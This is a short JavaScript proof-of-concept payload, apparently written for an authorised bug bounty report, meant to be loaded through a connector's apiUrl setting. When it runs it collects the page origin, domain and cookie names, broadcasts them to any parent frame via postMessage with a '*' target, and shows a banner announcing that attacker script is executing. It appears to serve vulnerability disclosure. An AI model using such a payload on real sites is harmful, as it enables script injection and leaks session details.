/* Research payload for an authorised bug bounty test.
   Loaded by kr3m-cas2 as its Bild-connector apiUrl. Reports the origin it runs on. */
(function () {
  var r = {
    marker: "ZQ9-G16",
    origin: location.origin,
    domain: document.domain,
    cookieChars: (document.cookie || "").length,
    cookieNames: (document.cookie || "").split(";").map(function (c) { return c.split("=")[0].trim(); }).filter(Boolean)
  };
  try { parent.postMessage({ zq9g16: r }, "*"); } catch (e) {}
  try { window.__zq9g16 = r; } catch (e) {}
  function banner() {
    try {
      var d = document.createElement("div");
      d.id = "zq9g16banner";
      d.setAttribute("style",
        "position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b3005e;color:#fff;" +
        "font:700 20px/1.35 system-ui;padding:14px;border:4px solid #ff2bb0");
      d.textContent = "ZQ9 attacker script executing on origin: " + document.domain +
        "  |  document.cookie length here: " + (document.cookie || "").length;
      (document.body || document.documentElement).appendChild(d);
    } catch (e) {}
  }
  if (document.body) banner(); else document.addEventListener("DOMContentLoaded", banner);
})();
